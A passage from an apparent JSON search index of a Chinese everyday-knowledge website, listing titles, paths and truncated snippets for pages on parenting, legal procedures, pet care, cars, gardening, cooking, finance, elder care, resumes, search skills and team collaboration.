  "k": " 育儿常识 别急着教， 先别做错。 ::: warn 免责 每个孩子情况不同， 具体问题请咨询儿科医生或专业机构 。 本篇只讲普遍性常识。 ::: ![别急着教，先别做错](../assets/img/parenting.svg) 一、0~3 岁几个关键点 月龄 关注 0~6 月 母乳/配方奶、按时接种、抬头 6~12 月 添加辅食、坐爬、长牙 1~2 岁 走路、说话、分离焦虑 2~3 岁 自我意识、\"不要\"期 发育有个体差异，晚一两个月通常正常，但明显落后要查。 二、喂养 6 月前：纯奶（母乳优先） 6 月后：加辅食（从米粉、菜泥开始，一次加一种） 1 岁后：可以和大人一起吃（少盐少糖） ::: danger 一岁前不要吃蜂蜜 可能含肉毒杆菌，婴儿肠道没发育好。 一岁前别喂蜂蜜，也别加盐。 ::: 三、发烧怎么处理 38.5℃ 以下：物理降温、多喝水、观察 38.5℃ 以上：按体重用退烧药（对乙酰氨基酚/布洛芬，二选一，别交替） 情况 立刻就医 3 个月以下发烧 任何体温都要去 精神差、叫不醒 立刻 抽搐 立刻 持续高烧 3 天不退 去 起疹子 + 高烧 去 四、安全（家里） □ 插座加保护盖 □ 桌角包防撞条 □ 药品、清洁剂放高处加锁 □ 窗户装防护网 □ 热水壶放里面 □ 小零件收起来（防误吞） 1~4 岁是意外伤害高发期，家里先排查一遍。 五、规矩怎么立 做法 效果 说清"
 },
 {
  "t": "法律实操",
  "s": "生活常识 · 劳动仲裁、消费维权、交通事故",
  "u": "pages/211-legal-advanced.html",
  "k": " 法律实操：真遇到事怎么办 知道权利是一回事， 知道怎么用是另一回事。 ::: warn 免责 本篇是流程科普， 不构成法律意见 。 12348 是全国免费法律援助热线。 ::: ![知道权利，也要知道怎么用](../assets/img/legal.svg) 一、劳动仲裁：被欠薪/被辞退 流程 ： 1. 收集证据（劳动合同、工资流水、考勤、聊天记录） 2. 先协商（留书面记录） 3. 去公司所在地劳动监察大队投诉，或直接申请劳动仲裁 4. 仲裁免费，时效一般为 1 年（从知道权利受损起） 常见可主张的 ： 情况 能要什么 拖欠工资 补发 + 可能加付赔偿金 违法辞退 2N 赔偿（或恢复劳动关系） 未签合同 最多 11 个月双倍工资 未缴社保 补缴 加班费 按 1.5/2/3 倍 ::: tip 证据最重要 工资流水、考勤记录、工作群聊天、邮件。 没有证据，说再多也没用。 趁在职时把证据存好。 ::: 二、消费维权 1. 找商家协商（保留聊天/录音） 2. 打 12315 或全国 12315 平台投诉 3. 找消协 4. 起诉（金额小可走小额诉讼） 情形 可主张 假货 退一赔三（不足 500 按 500） 食品问题 退一赔十（不足 1000 按 1000） 七日无理由退货 网购非定制品 预付卡跑路 投诉 + 起诉 三、交通事故 1. 先确保安全，开双闪，放三角牌 2. 有人受伤先打"
 },
 {
  "t": "宠物健康与就医",
  "s": "生活常识 · 异常信号、疫苗、忌口",
  "u": "pages/212-pet-health.html",
  "k": " 宠物健康与就医 养它十几年， 得知道它什么时候不舒服。 ::: warn 免责 本篇是养宠常识， 具体诊断请去正规宠物医院 。 ::: ![它不会说，你得会看](../assets/img/pet health.svg) 一、先学会看\"正常\" 指标 猫 狗 体温 38~39.2℃ 38~39℃ 心率 120~220 次/分 60~160 次/分 呼吸 20~30 次/分 10~30 次/分 平时知道正常值，异常时才有对比。 二、必须立刻就医的信号 □ 尿不出（尤其公猫） □ 呼吸急促 / 张嘴呼吸 □ 持续呕吐腹泻超过 24 小时 □ 抽搐 □ 精神萎靡、叫不醒 □ 误食药物/巧克力/洋葱/葡萄 □ 外伤出血不止 □ 腹部胀大、硬 ::: danger 猫尿闭是急症 公猫尿道细， 24 小时内可能致命 。 发现频繁进猫砂盆却尿不出，立刻送医。 ::: 三、常见问题 症状 可能 呕吐毛球 正常，频繁则要查 拉稀 换粮、寄生虫、肠炎 掉毛严重 换毛季 / 皮肤病 / 压力 耳朵有黑渣 耳螨 频繁挠痒 皮肤病/过敏 眼屎多 结膜炎/呼吸道感染 四、疫苗与驱虫 项目 频率 猫三联 / 犬四联 幼年 3 针，成年每年 1 针 狂犬 每年 体内驱虫 3 个月一次 体外驱虫 1~3 个月一次 按时做，别省这个钱。 五、绝育 好处 说明 减少疾病 子宫蓄脓、乳腺肿瘤、前列腺问题 减少行为问题 乱"
 },
 {
  "t": "汽车常识",
  "s": "生活常识 · 选车、保养、事故、高速保命",
  "u": "pages/213-car.html",
  "k": " 汽车常识 不一定马上要买车， 但这些迟早用得上。 ![买得起，也养得起](../assets/img/car.svg) 一、买之前先算总账 项 每年大概 保险 3000~6000 油/电 5000~12000 保养 1000~3000 停车 2000~10000 折旧 车价的 10%~15% ::: tip 一句话 买车的钱只是开始，养车的钱才是大头。 先算\"每年固定支出能不能扛\"，再决定买不买。 ::: 二、油车 vs 电车 vs 混动 油车 电车 混动 用车成本 高 低 中 长途 方便 要规划充电 方便 充电条件 不需要 必须有车位/桩 不挑 保值 较好 一般 较好 没有固定车位、常跑长途 → 油车或混动；有桩、市区通勤 → 电车。 三、看车看什么 □ 三大件：发动机 / 变速箱 / 底盘 □ 安全配置：ESP、气囊数量、AEB □ 空间：后排腿部、后备箱 □ 保养成本（问 4S 店每次多少） □ 保值率（查二手车价格） 别只看外观和屏幕大小。 四、试驾要看什么 试什么 怎么看 起步 有没有顿挫 刹车 线性还是点头 转弯 侧倾大不大 隔音 上高速听风噪胎噪 视野 A 柱挡不挡 座椅 开 20 分钟腰累不累 五、日常保养（不用记太多） 项目 周期 机油机滤 5000~10000 km 空气滤芯 1~2 万 km 刹车片 3~5 万 km（听声音） 轮胎 5~6 万 km 或 5"
 },
 {
  "t": "园艺入门",
  "s": "生活常识 · 光照浇水、换盆、常见病",
  "u": "pages/214-gardening.html",
  "k": " 园艺入门 养死过几盆很正常， 知道为什么死的就不算白死。 ![养死几盆，才叫入门](../assets/img/gardening.svg) 一、先破三个误区 误区 真相 多浇水 = 照顾 浇水过多是头号杀手 放阳台就好 有的要晒，有的要阴 施肥越多越好 会烧根 二、养活的关键：光、水、土 ① 光 类型 适合 全日照（6h+） 月季、多肉、茉莉 半阴（3~4h） 绿萝、龟背竹、吊兰 耐阴 蕨类、虎皮兰 买之前先看你家窗户朝哪。 ② 水 见干见湿：土表干了再浇，浇就浇透 宁干勿湿：多肉、仙人掌 保持湿润：蕨类、竹芋 判断方法：手指插进土里 2~3 cm，干了才浇。 ::: warn 托盘里的积水要倒掉 根泡在水里会烂。 浇完 10 分钟，把托盘里的水倒掉。 ::: ③ 土 别用楼下挖的土 （板结、有虫）。 买\"营养土\"，或者自己配： 园土 4 : 泥炭 4 : 珍珠岩 2 三、新手最适合的五种 植物 特点 绿萝 耐阴、好活、能水培 虎皮兰 一个月浇一次都行 吊兰 长得快，能分株 龟背竹 观叶，耐阴 多肉 晒太阳、少浇水 先养活这几种，再挑战难的。 四、浇水的正确姿势 1. 摸土（干不干） 2. 沿盆边慢慢浇，浇到盆底出水 3. 倒掉托盘积水 4. 早上或傍晚浇（中午太热） 自来水最好晾一天再用（去氯）。 五、换盆 什么时候换 ： □ 根从盆底钻出来 □ 水浇下去立刻流出（根长满了）"
 },
 {
  "t": "烹饪进阶",
  "s": "生活常识 · 火候、调味、五道拿手菜",
  "u": "pages/215-cooking-advanced.html",
  "k": " 烹饪进阶 会做几道菜之后， 该学\"为什么好吃\"了。 ::: tip 前置 没基础的先看 [做饭入门](167 cooking.html)。 ::: ![火候调味时间](../assets/img/cooking.svg) 一、好菜的三个变量 火候 × 调味 × 时间 同一道菜，差的就是这三样。 二、火候：什么时候用大火 场景 火 为什么 爆炒青菜 大火 快速断生，不出水 煎鱼 中火 大火外焦里生 炖肉 小火 慢慢软烂 收汁 中大火 蒸发水分 滑炒肉丝 中大火 快熟不老 ::: tip 锅要够热再下菜 锅冒烟了再倒油，油热了再下菜。 不然就是\"煮\"不是\"炒\"。 ::: 三、调味：顺序比比例重要 ① 先定基础味（盐、酱油） ② 再补鲜味（蚝油、糖、高汤） ③ 最后增香（香油、葱花、蒜末） ④ 出锅前尝一次 糖不只是甜，还能\"提鲜、中和咸、上色\"。 四、五个核心技巧 ① 焯水 肉：冷水下锅（血水慢慢出） 菜：沸水下锅（快，保持翠绿） ② 腌制 目的 用什么 去腥 料酒、姜、葱 嫩肉 淀粉、蛋清、少许油 入味 盐、酱油（提前 10~20 分钟） 腌肉时\"上浆\"（淀粉+水抓匀）能让肉滑嫩。 ③ 勾芡 淀粉 : 水 = 1 : 3 出锅前淋入，翻两下就关火 汤汁浓稠挂得住，口感立刻上一档。 ④ 收汁 大火蒸发水分，让味道浓缩。 注意别收过头—— 糖多的菜容易糊 。 ⑤ 淋油 出锅前淋一勺热油"
 },
 {
  "t": "旅行进阶",
  "s": "生活常识 · 四步规划、住宿、安全",
  "u": "pages/216-travel-advanced.html",
  "k": " 旅行进阶 会订票只是入门， 会规划才玩得舒服。 ::: tip 前置 先看 [旅行规划](186 travel plan.html)。 ::: ![会规划，才玩得舒服](../assets/img/travel.svg) 一、自由行的四步规划法 ① 定时间 → 决定去哪（气候/旺季） ② 定大交通 → 机票/火车（价格锚点） ③ 定住宿 → 按\"交通便利\"选，不按便宜 ④ 排行程 → 每天 2~3 个点，留机动 顺序不能反 ——先订机票再看住宿，会省很多。 二、行程怎么排才不赶 错误排法 正确排法 一天 5 个景点 一天 2~3 个 全排在市中心以外 按\"片区\"聚类 不看交通时间 留出 1 小时/次 没有机动 留半天缓冲 ::: tip 片区法 把景点按地图分成几个片区，一天玩一个片区。 省下来的交通时间，够多吃一顿。 ::: 三、住宿怎么选 关键 说明 位置 靠近地铁/公交枢纽 便宜 评价 只看\"隔音\"\"卫生\"\"安全\" 退改 选可免费取消的 周边 有没有便利店/吃饭的地方 住得远，每天多花两小时在路上。 四、省钱但不难受 □ 错峰：工作日、淡季 □ 提前订：火车 15 天，机票 1~2 个月 □ 学生证/青年卡 □ 城市通票（地铁 3 日票） □ 住青旅/民宿 □ 自己带水和小零食 五、行李的\"三件套原则\" 每一类只带三件： 上衣 3 件、下装 2 件、鞋 2 双 够穿一周，而"
 },
 {
  "t": "家庭财务规划",
  "s": "生活常识 · 预算、应急金、保险顺序、夫妻管钱",
  "u": "pages/217-family-finance.html",
  "k": " 家庭财务规划 一个人省钱靠记账， 一家人过日子靠规划。 ![一家人过日子靠规划](../assets/img/famfin.svg) 一、先算清楚\"每月能剩多少\" 月收入 − 固定支出 − 可变支出 = 结余 类别 包含 固定 房租/房贷、保险、水电、通勤 可变 吃饭、购物、娱乐 结余 存起来 / 还债 先算三个月，你才知道真实水平。 二、家庭预算的三个比例 50% 必要支出（住、吃、行、教育） 30% 生活质量（娱乐、旅行、爱好） 20% 储蓄与保障（应急金、保险、投资） ::: tip 比例可以调，但顺序不能反 如果必要支出已经超过 70%，说明 结构有问题 （房租太高 / 收入不够）。 先解决结构，再谈理财。 ::: 三、应急金：家庭的\"安全气囊\" 家庭情况 建议 双职工、无房贷 3 个月支出 单收入 / 有房贷 6 个月 有小孩 / 收入不稳 6~12 个月 这笔钱只放活期或货币基金，不投资。 四、大额支出要\"三次确认\" 第一次：想要吗（情绪） 隔一周：还需要吗（冷静期） 再一周：钱够吗、影响应急金吗（理性） 冲动买大件，是家庭财务最大的漏洞。 五、保险怎么配（按顺序） 顺序 类型 给谁 1 医保 全家 2 意外险 全家（便宜） 3 百万医疗 大人 4 重疾险 家庭经济支柱 5 定期寿险 有房贷/有娃的 ::: danger 给孩子买一堆，大人裸奔 先保挣钱的人。 大人才"
 },
 {
  "t": "照顾长辈",
  "s": "生活常识 · 防跌倒、陪诊、用药、异地",
  "u": "pages/218-care-elderly.html",
  "k": " 照顾长辈 不是等他们病了才照顾， 是提前把风险降下来。 ![提前把风险降下来](../assets/img/elderly.svg) 一、最该防的是\"跌倒\" 老人跌倒后一年内的失能风险很高。 □ 卫生间装扶手、铺防滑垫 □ 夜间留一盏小夜灯 □ 地面不要有电线、杂物 □ 拖鞋要防滑、合脚 □ 起身慢一点（先坐 30 秒再站） ::: danger 摔了别急着扶 如果怀疑骨折或髋部受伤， 别搬动 ，先打 120。 \"扶起来走走看\"可能造成二次损伤。 ::: 二、体检怎么安排 年龄 重点 60+ 血压、血糖、血脂、心电图、骨密度 65+ 加眼底、听力、认知筛查 有慢病 按医嘱复查，别自己停 体检报告要存起来，看趋势比看单次重要。 三、慢病管理 病 关键 高血压 每天固定时间量、记录、 别自行停药 糖尿病 控饮食、测血糖、 护足 （每天看脚） 心脏病 备硝酸甘油、知道急救电话 骨质疏松 补钙 + 维 D + 负重运动 四、用药安全（最容易出事） □ 用药清单（药名、剂量、时间） □ 用分药盒 □ 定期清理过期药 □ 别自己加量、停药 □ 多种药同吃要问医生 ::: warn 老人常同时看几个科 不同医生开的药可能冲突。 把所有药带给一个医生看一遍。 ::: 五、陪诊的实用技巧 □ 提前挂号、带齐资料（病历、检查单、药） □ 把症状写下来（什么时候开始、什么感觉） □ 帮他们记医嘱（他们"
 },
 {
  "t": "二手交易与防坑",
  "s": "生活常识 · 定价、验货、面交、骗局",
  "u": "pages/219-secondhand.html",
  "k": " 二手交易与防坑 卖闲置能回血， 买二手能省钱——前提是不被坑。 ![二手交易，别踩坑](../assets/img/secondhand.svg) 一、卖东西：先定价 原价的 40%~70%（看新旧、看是否热门） 品类 保值率 数码（苹果） 较高 数码（其他） 一般 家电 低 服饰 很低 定高了没人问，定低了自己亏。 二、卖东西：拍照与描述 □ 自然光下拍，别用滤镜 □ 拍瑕疵特写（省得后面扯皮） □ 写清：几成新、买了多久、有没有修过 □ 附上购买凭证（有的话） ::: tip 诚实反而卖得快 把瑕疵写清楚，买家心里有底，很快就成交。 藏问题 → 到手退货 → 更麻烦。 ::: 三、买东西：三看 看什么 怎么判断 信用 平台信用分、历史评价 历史 卖过什么（全是同类新品 → 可能是商家） 描述 有没有实拍图、瑕疵说明 四、面交的规矩 □ 约在人多的地方（商场、地铁站） □ 白天 □ 先验货再付款 □ 最好带上朋友 □ 不转账到陌生个人账户（走平台） ::: danger 三种立刻走人的信号 ① 让你 先付定金 再看货 ② 约在偏僻地方 ③ 说\"平台坏了，加微信交易\" ::: 五、验机要点（数码） □ 序列号对得上（官网查保修） □ 屏幕：纯色背景下看坏点 □ 电池：循环次数 / 健康度 □ 功能：摄像头、扬声器、充电口、按键 □ 有锁吗（激活锁 / ID 锁） □ 拆过吗（螺丝"
 },
 {
  "t": "请人上门服务",
  "s": "生活常识 · 保洁、维修、搬家、防套路",
  "u": "pages/220-home-service.html",
  "k": " 请人上门：保洁、维修、搬家 有些活自己干不了， 但请人也可能踩坑。 ![请人上门，先问清价](../assets/img/homeservice.svg) 一、什么时候该请人 该请 可以自己来 燃气管线 换灯泡 主线路、配电箱 通下水道 承重结构 装家具 高空作业（空调外机） 换水龙头 大扫除（年底） 日常清洁 涉及\"安全\"和\"高空\"的，别省这个钱。 二、找人的三个渠道 渠道 特点 平台 （家政 App、维修平台） 有评价、有售后，贵一点 物业推荐 相对靠谱，出问题能找到人 熟人介绍 最可靠，但看运气 ::: warn 楼道小广告 便宜、快，但 没有售后，出问题找不到人 。 尤其别让陌生人单独进屋。 ::: 三、保洁：怎么下单 □ 说清面积、几室几厅 □ 说明要\"日常保洁\"还是\"深度保洁\" □ 问清：含不含窗户、油烟机、家电内部 □ 确认几个人、干多久 □ 确认价格是否含耗材 \"深度保洁\"和\"日常保洁\"差一倍价格。 四、维修：防\"小病大修\" 常见套路 ： 说一个小毛病 → 拆开 → 说\"这个也坏了\" → 加钱 应对 ： □ 先问\"上门费多少、检测费多少\" □ 要求先说价格再动手 □ 换下来的旧件要求留下 □ 大额维修要第二家报价 ::: danger 三种别答应 ① 不报价就开始拆 ② 说\"必须换总成\"却不解释 ③ 要求现金、不给发票 ::: 五、搬家：算清隐形成本 费用项 注意"
 },
 {
  "t": "邻里与物业",
  "s": "生活常识 · 噪音、装修、报修、漏水责任",
  "u": "pages/221-neighbors.html",
  "k": " 邻里与物业 住得舒不舒服， 一半看邻居，一半看物业。 ![远亲不如近邻](../assets/img/neighbors.svg) 一、和邻居相处的三条 ① 噪音是头号矛盾（装修、电视、宠物、深夜走动） ② 公共区域别占（鞋柜、杂物、晾晒） ③ 有事先说，别憋着 ::: tip 处理噪音的顺序 先自己忍一次 → 再当面说一次 → 还不行找物业 → 最后报警。 跳过沟通直接投诉，关系就僵了。 ::: 二、装修期的规矩 规矩 说明 时间 一般工作日 8:00~12:00、14:00~18:00（各地不同） 提前打招呼 贴个条、送点小礼物，能省很多抱怨 防水试验 提前通知楼下 垃圾清运 别堆在楼道 三、物业费该交吗 该交。 但要知道钱花在哪： □ 公共区域保洁 □ 电梯维护 □ 绿化 □ 安保 □ 公共维修 物业不作为怎么办 ： 1. 找物业客服（留记录） 2. 找业委会 3. 打 12345 投诉 4. 联合业主（人数多才有效） 四、报修流程 1. 拍照（故障现状） 2. 物业 App / 电话报修，记下工单号 3. 约定上门时间 4. 修完验收、签字 没有工单号的报修，容易石沉大海。 五、公共区域的边界 能做 不能做 门口放拖鞋架（不影响通行） 占楼道堆杂物 阳台晾衣服 高空抛物 养宠物（多数小区允许） 不牵绳、不清粪便 装修 砸承重墙 ::: danger 高空抛物 不管有没有砸"
 },
 {
  "t": "洗衣与衣物护理",
  "s": "生活常识 · 水洗标、去渍、晾晒收纳",
  "u": "pages/222-laundry.html",
  "k": " 洗衣与衣物护理 衣服不是穿坏的， 是洗坏的。 ![衣服是洗坏的](../assets/img/laundry.svg) 一、先看水洗标 衣服内侧那个小标签，图标就几个： 图标 意思 🪣 里有数字 最高水温（30/40/60） 🪣 有手 只能手洗 △ 打叉 不能漂白 方框里圆圈 可烘干 熨斗 可熨烫，点数表示温度 圆圈打叉 不能干洗 看不懂就按最保守的洗：冷水、轻柔、阴干。 二、分类洗 □ 深色 / 浅色 分开 □ 内衣 / 外衣 分开 □ 新买的深色衣服，前几次单独洗（会掉色） □ 有拉链的拉上，扣子扣好 □ 毛衣、丝质装洗衣袋 三、温度与洗涤剂 温度 适合 冷水（30℃以下） 深色、羊毛、丝、易缩水 40℃ 日常棉质 60℃ 床单、毛巾（杀菌） 洗衣液比洗衣粉好溶解 ，冷水也能用。 ::: warn 洗衣液别倒太多 多了漂不干净，残留在衣服上会 发硬、发痒 。 按瓶身刻度，宁少勿多。 ::: 四、几类衣服的特殊处理 材质 怎么洗 羊毛 冷水 + 羊毛专用洗剂， 别拧 ，平铺阴干 丝绸 手洗、中性洗剂、别暴晒 羽绒服 专用洗剂，甩干后 拍打恢复蓬松 牛仔裤 翻面冷水洗，少洗 白衬衫 领口袖口先涂洗剂搓一下 五、去渍对照表 污渍 方法 油渍 洗洁精直接涂，静置 5 分钟再洗 血渍 冷水 + 肥皂（热水会凝固） 咖啡/茶 小苏打 + 温水 汗黄 白醋 + 小苏打浸泡 墨渍 酒精 / "
 },
 {
  "t": "护肤常识",
  "s": "生活常识 · 三步流程、防晒、别被忽悠",
  "u": "pages/223-skin.html",
  "k": " 护肤常识 不用买一柜子瓶瓶罐罐， 把三件事做对就够。 ::: warn 免责 本篇是常识科普， 皮肤问题请找皮肤科医生 。 ::: ![三步就够，别买一柜子](../assets/img/skin.svg) 一、三步基本流程 早上：清洁 → 保湿 → 防晒 晚上：清洁 → 保湿 就这三步。 其他都是\"加分项\"。 二、清洁 类型 适合 氨基酸洁面 大多数肤质（温和） 皂基洁面 大油皮，别天天用 卸妆油/水 化了妆、涂了防晒 ::: warn 一天别洗超过两次 过度清洁会破坏皮肤屏障 ，越洗越油、越洗越敏感。 ::: 三、保湿 成分 作用 甘油、玻尿酸 吸水（补水） 神经酰胺、角鲨烷 锁水（修屏障） 凡士林 最强封闭（干皮救急） 干皮选霜，油皮选乳/啫喱。 四、防晒（最重要的一步） 场景 建议 室内靠窗 也要涂 通勤 SPF30 PA+++ 户外长时间 SPF50+，2 小时补涂 防晒不是防黑，是防老和防皮肤癌。 ::: danger 阴天也要防晒 紫外线穿透云层。 阴天不涂，晒伤照样发生。 ::: 五、常见皮肤问题 问题 常见原因 别做什么 长痘 油脂分泌 + 毛孔堵塞 别挤 闭口 角质堆积 别用手抠 敏感泛红 屏障受损 停用刺激性产品 干燥起皮 缺水缺油 别用热水洗脸 六、痘痘怎么处理 □ 温和清洁，别搓 □ 别挤（会留坑和感染） □ 严重的话看皮肤科，别自己刷酸 □ 枕套毛巾常"
 },
 {
  "t": "送礼与人情往来",
  "s": "生活常识 · 按对象选、红包、收礼回礼",
  "u": "pages/224-gifting.html",
  "k": " 送礼与人情往来 送礼送的不是价格， 是\"我记住了你\"。 ![送的是「我记得你」](../assets/img/gifting.svg) 一、先想清楚三件事 ① 什么关系（长辈/朋友/同事/客户） ② 什么场合（生日/节日/感谢/道歉） ③ 什么预算（超过承受范围就变味了） 二、通用原则 原则 说明 实用 会用得上的，比摆件强 消耗品优先 茶叶、食品、护肤品（不占地方） 别送太贵 会让对方有压力 带一点\"专属感\" 知道他喜欢什么 ::: tip 最不容易出错的 吃的东西 + 一张手写卡片。 几乎不会踩雷。 ::: 三、按对象选 对象 合适 别送 长辈 保健品（正规）、茶叶、保暖用品 太潮的东西 朋友 书、香薰、零食、体验类 太贵重的 同事 咖啡、办公小物 私人物品 客户 有品质的办公/茶礼 现金、太贵的 四、红包与礼金 □ 用新钞 □ 金额避开 4，多用 6、8、9 □ 白事用单数，红事用双数（部分地区习俗） □ 装在红包里，别直接转账（除非对方要求） ::: warn 各地习俗不同 不确定就问当地朋友。 送错了比不送更尴尬。 ::: 五、收礼怎么办 □ 当面打开（有些场合不适合，看情况） □ 真诚道谢，说清\"我很喜欢这个\" □ 记下来（下次回礼） □ 不合适的别当面说 六、人情往来的度 □ 别人请客，下次你请 □ 收到礼物，记着回 □ 不攀比（量力而行） □ 不欠太久（欠久了会变"
 },
 {
  "t": "读书与选书",
  "s": "生活常识 · 怎么选、怎么记、读多少",
  "u": "pages/225-reading.html",
  "k": " 读书与选书 读书不是为了读完， 是为了用上一点。 ![记住一本胜过翻完十本](../assets/img/reading.svg) 一、怎么选书（三步） ① 先看目录和序（判断讲什么、写给谁） ② 看评价但别只看分数（看差评说什么） ③ 试读一章（能不能读下去） ::: tip 一个硬标准 读不下去就放下。 不是你不行，是这本书此刻不适合你。 ::: 二、书的三种 类型 怎么读 工具书 （技术、方法） 跳读，只取要用的 认知书 （思想、观点） 精读 + 做笔记 消遣书 （小说、散文） 随便读，享受就行 别用读小说的方式读工具书。 三、读完记不住怎么办 因为你在\"输入\"，没在\"输出\"。 方法 做法 一句话总结 读完全书用一句话说清它讲什么 三个收获 写下三个能用的点 讲给别人 说给朋友听（费曼技巧） 立刻用一次 用上一个方法 ::: tip 最有效的 读完立刻找一个地方用。 用不上，说明这本书对现在的你没用。 ::: 四、读书笔记怎么写 markdown 书名 一句话 这本书讲什么 三个能用的点 1. 2. 3. 我不同意的 ... 我要去试的 ... \"我不同意的\"这一栏最有价值 ——说明你在思考，不是照抄。 五、读多少算合适 每周 1 本（非虚构） → 一年 50 本，已经很多 每天 20 分钟 → 一年能读完 10~15 本 不用比数量。 记住一本，比翻完十本强。 六、碎片时"
 },
 {
  "t": "求职与简历",
  "s": "求职与成长 · 简历怎么写、面试问什么",
  "u": "pages/51-career.html",
  "k": " 求职与简历 学校不教，但 迟早要用 。 一、计算机应用技术能做什么 方向 入门门槛 起薪水平 特点 前端开发 中 中 需求多，作品可展示 后端开发 中高 中高 逻辑要求高 测试工程师 低 中低 入门友好，可转开发 运维 / 实施 低 中低 需要 Linux、网络基础 UI / 设计 中 中 需要作品集 技术支持 低 低 锻炼沟通，易转岗 ::: tip 一条实话 专科起点，最先要过的是\"能干活\"这一关 ，不是学历关。 作品集、证书、实习经历，比绩点有用得多。 ::: 二、简历怎么写 一页纸原则 基本信息（姓名/电话/邮箱/城市） 求职意向 技能清单 项目经历（最重要） 教育背景 证书/荣誉 项目怎么写（重点） 差的写法： 参与了学生管理系统开发 好的写法： 学生成绩查询系统（个人项目） · 技术：Vue 3 + Vite + axios · 功能：列表、搜索、详情页、成绩统计 · 做了什么：用组合式 API 封装了请求模块，统一处理 loading 和错误 · 结果：首屏加载从 3.2s 优化到 1.1s（路由懒加载） · 地址：github.com/xxx/score system ::: tip 三条公式 做什么 + 用什么技术 + 有什么结果 有数字最好（加载时间、数据量、并发数）。 ::: 技能栏怎么写 别写\"精通\"（面试官会往死里问）。 写法 建议 精通 Vue ❌ 太"
 },
 {
  "t": "提问的艺术",
  "s": "求职与成长 · 怎么问才有人愿意答",
  "u": "pages/89-ask.html",
  "k": " 提问的艺术 同一个问题， 问法决定你能不能得到答案。 一、糟糕的提问 \"我的代码报错了，怎么办\" \"这个怎么弄\" \"有没有大佬\" 信息量为零 ，别人只能反问，来回好几轮。 二、好的提问模板 1. 我想做什么 2. 我做了什么 3. 出现了什么（报错原文） 4. 我猜是什么原因 5. 环境（系统 / 版本） 例 ： 我想在 Vue 项目里请求接口。 我写了： const res = await axios.get('/api/list') 报错： Access to XMLHttpRequest ... blocked by CORS policy 我猜是跨域问题，试过在 vite.config.js 加 proxy 但没生效。 环境：Vue 3 + Vite 5 + Chrome 120 请问 proxy 配置哪里写错了？ ::: tip 这一条能救命 带上\"我试过什么\" ，别人就不会重复你已经做过的事。 ::: 三、贴代码的原则 要做 别做 贴最小可复现代码 贴 500 行整个文件 贴报错全文 截图一半 说明期望 vs 实际 \"它不work\" 最小复现 ：把问题剥离到只剩必要代码。很多时候你自己就发现原因了。 四、去哪里问 场景 去哪 报错 搜索引擎（原文 + 引号） 概念 官方文档 / 本站 具体技术 Stack Overflow / 掘金 / 思否 中文社区 V2EX、贴吧"
 },
 {
  "t": "信息检索",
  "s": "求职与成长 · 搜索语法、判断信息质量",
  "u": "pages/90-search.html",
  "k": " 信息检索 搜商是 21 世纪最重要的技能之一。 一、关键词怎么选 差 好 \"电脑坏了\" \"开机风扇转 黑屏 无显示\" \"Vue 报错\" \"Vue Cannot read properties of undefined reading map\" \"怎么学编程\" \"零基础 学 Python 路线 三个月\" 用\"现象词\"而不是\"感受词\"。 二、搜索语法 语法 作用 例子 \"精确短语\" 必须连续出现 \"connection refused\" 词 排除 python 蛇 site: 限定站点 site:zhihu.com 跨域 filetype: 限定格式 filetype:pdf 计算机网络 intitle: 标题包含 intitle:教程 Vue 通配 Vue 报错 三、搜报错的标准流程 1. 复制报错原文（不要自己描述） 2. 加引号 3. 加上语言/框架名 4. 去掉自己的变量名、路径 ❌ 我的 vue 项目 axios 报错了 ✅ \"AxiosError: Request failed with status code 404\" vue 四、判断信息质量 信号 可信度 官方文档 ★★★★★ Stack Overflow 高票答案 ★★★★ 技术博客（有日期） ★★★ 无日期、无作者的转载 ★★ 内容农场（大量SEO堆砌） ★ ::: warn 注意文章日期 技术文章 3 年前的经"
 },
 {
  "t": "文档写作",
  "s": "求职与成长 · README、接口文档、笔记",
  "u": "pages/95-docs.html",
  "k": " 文档写作 代码写得好的人不少， 能把事说清楚的人不多。 一、三种文档 类型 读者 作用 README 第一次来的人 是什么、怎么用 接口文档 调用方 参数、返回、错误 设计文档 团队 为什么这么做 二、README 模板 markdown 项目名 一句话说明这是什么。 功能 功能一 功能二 环境要求 Node 20+，npm 10+ 安装 \\ \\ \\ bash npm install \\ \\ \\ 使用 \\ \\ \\ bash npm run dev \\ \\ \\ 配置 变量 说明 API_URL 接口地址 截图 ![截图](screenshot.png) 常见问题 Q: 启动报错 xxx？ A: 先 npm install。 许可 MIT ::: tip 五块结构 是什么 → 怎么装 → 怎么跑 → 长什么样 → 许可 ::: 三、写作的原则 原则 说明 先结论 先说结论，再说原因 短句 一句一个意思 多用列表 比大段文字好读 给例子 一个例子胜过三句解释 少用\"可能\"\"大概\" 不确定就说不确定 四、技术写作的常见毛病 毛病 改法 \"显然\" 删掉，不显然的人很多 \"很简单\" 删掉，会让人不敢问 大段无分段 拆成列表/小标题 只有原理没有例子 补一个能跑的 五、写学习笔记 markdown 标题 一句话结论 为什么 怎么做（步骤） 踩过的坑 参考 \"踩过的坑\"这一节最有价值 ，因为别人"
 },
 {
  "t": "团队协作",
  "s": "求职与成长 · Git 协作、代码评审、沟通",
  "u": "pages/96-team.html",
  "k": " 团队协作 一个人写代码是手艺， 一群人写代码是工程。 一、协作的三条底线 1. 代码要能跑（别把主干搞挂） 2. 改动要说清楚（commit / PR 说明） 3. 不动别人的东西（先沟通） 二、Git 协作流程 pull 最新 → 开分支 → 改代码 → 提交 → push → PR → review → 合并 每天开工第一件事： git pull 。 三、代码评审（Code Review） 评审的人看什么 ： 关注点 说明 逻辑对不对 边界条件、异常 有没有安全问题 注入、权限 可读性 命名、结构 有没有重复 该抽函数 测试够不够 核心逻辑 被评审的人怎么应对 ： 别把意见当人身攻击 不确定就问\"为什么\" 改完回复\"已改\"或\"我认为不改，因为…\" ::: tip 一条礼仪 评审对事不对人。 说\"这里可能会有并发问题\"，不说\"你怎么连这个都不懂\"。 ::: 四、沟通的四个习惯 习惯 好处 先说结论 别人不用猜 带上截图/日志 减少来回 明确要谁做什么 别用\"大家看看\" 及时同步进度 卡住了要说 五、遇到分歧 1. 摆事实（数据、日志、文档） 2. 说影响（对进度、对用户） 3. 找折中（先这样，后面再优化） 4. 定不了就升级给负责人 别在群里吵，约个 10 分钟语音。 六、文档与交接 场景 要写什么 新功能 设计说明、接口文档 环境搭建 一步步的 README 离职/换岗 交"
 },
 {
  "t": "职业规划",
  "s": "求职与成长 · 三年路线、技术栈选择",
  "u": "pages/97-plan.html",
